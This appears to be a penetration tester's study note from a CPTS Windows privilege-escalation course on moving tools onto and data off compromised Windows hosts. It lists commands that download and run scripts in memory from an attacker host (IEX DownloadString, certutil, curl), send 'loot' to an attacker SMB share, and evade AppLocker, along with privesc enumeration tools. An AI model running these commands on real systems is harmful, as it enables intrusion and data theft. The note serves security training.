---
title: File transfer and execution
area: windows
type: reference
source: CPTS Windows PrivEsc module; personal field notes
updated: 2026-12-24
tags: [windows, enumeration, transfer]
---
# File transfer and execution

Sooner or later you need your tools on the box (enumeration scripts, exploits) and results off it. Use these only on lab machines and targets you’re authorised to test.

## Serve files from your attack box (Linux)

Run one of these in the folder that holds your tools, then fetch from Windows.

```bash
python3 -m http.server 8000                 # serve the current folder over HTTP
impacket-smbserver share . -smb2support     # SMB share; add -username u -password p if anonymous is blocked
```

## Download onto Windows

Several ways to fetch one file. If the first is blocked, try the next.

```powershell
Invoke-WebRequest http://<attacker>:8000/tool.exe -OutFile C:\Windows\Tasks\tool.exe     # alias: iwr, wget, curl (in Windows PowerShell 5.1)
(New-Object Net.WebClient).DownloadFile('http://<attacker>:8000/tool.exe','C:\Windows\Tasks\tool.exe')
certutil -urlcache -split -f http://<attacker>:8000/tool.exe tool.exe     # old tool, often flagged by AV
curl.exe -o tool.exe http://<attacker>:8000/tool.exe                      # real curl on Windows 10+
copy \\<attacker>\share\tool.exe .                                         # from your SMB share
```

Add `-UseBasicParsing` to `Invoke-WebRequest` on old systems without Internet Explorer set up.

## Run a script in memory (no file on disk)

Downloads the script as text and runs it straight away, so no file is saved.

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<attacker>:8000/script.ps1')
IEX (iwr http://<attacker>:8000/script.ps1 -UseBasicParsing).Content
```

After loading, call the script’s function, for example `Invoke-PrivescCheck` or `Invoke-AllChecks`.

## Upload results back

Get output off the box for reading or offline cracking.

```powershell
copy C:\loot\out.txt \\<attacker>\share\                         # to your SMB share
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\loot\out.zip'))   # copy-paste as Base64 if nothing else works
Compress-Archive C:\loot -DestinationPath C:\Windows\Tasks\loot.zip
```

On Linux, decode with `base64 -d out.b64 > out.zip`.

## Check a file arrived intact

Compare hashes on both sides. If they differ, download again.

```powershell
Get-FileHash C:\Windows\Tasks\tool.exe -Algorithm MD5     # compare with md5sum on your box
```

## Good places to drop files

Folders a normal user can write to.

| Folder | Why |
| --- | --- |
| `$env:TEMP` (`C:\Users\<you>\AppData\Local\Temp`) | always writable by you |
| `C:\Windows\Tasks`, `C:\Windows\Temp` | writable by users and inside `C:\Windows`, which default AppLocker rules allow |
| `C:\Users\Public` | writable by all users |

## Running things as someone else

Start a program with another account’s login.

```powershell
runas /user:<user> cmd.exe
runas /savecred /user:<user> cmd.exe                          # uses cmdkey-stored credentials
Start-Process powershell -Credential (Get-Credential)
Start-Process powershell -Verb RunAs                          # elevate (UAC prompt; you need an admin account)
Enter-PSSession -ComputerName <host> -Credential <user>       # WinRM
```

## Common enumeration tools (module context)

They automate the checks in this vault.

| Tool | What it does |
| --- | --- |
| `winPEAS` | broad automated enumeration, colour-coded findings |
| `PrivescCheck.ps1` | PowerShell privesc checks, readable report |
| `PowerUp.ps1` (`Invoke-AllChecks`) | services, paths, registry, AlwaysInstallElevated |
| `Seatbelt` | host survey (C#) |
| `SharpUp` | C# port of PowerUp |
| `Watson` / `WES-NG` | missing patches → known exploits |
| Sysinternals `accesschk`, `Autoruns`, `procmon` | permissions, autostart locations, what a process reads |

Automated tools miss things and flag false positives. Confirm every finding by hand with the commands in the other notes (start from [[00 Index]]).

## Common mistakes

- Forgetting a port in the URL, or a firewall blocking the port on your attack box.
- Saving to a folder you can’t write to, or one AppLocker blocks.
- Using `curl` in Windows PowerShell 5.1 and getting `Invoke-WebRequest` (it’s an alias). Use `curl.exe`.
- Running a tool without first checking Defender: it gets deleted and you may set off alerts.

---
→ attack: [[CPTS/30-Access/Transfer-Windows-Download|Transfer-Windows-Download]] · [[CPTS/30-Access/Transfer-Windows-Upload|Transfer-Windows-Upload]] · [[CPTS/30-Access/Transfer-Servers|Transfer-Servers]]  
see also: [[Defences and restrictions]]  
back to [[00 Index]]
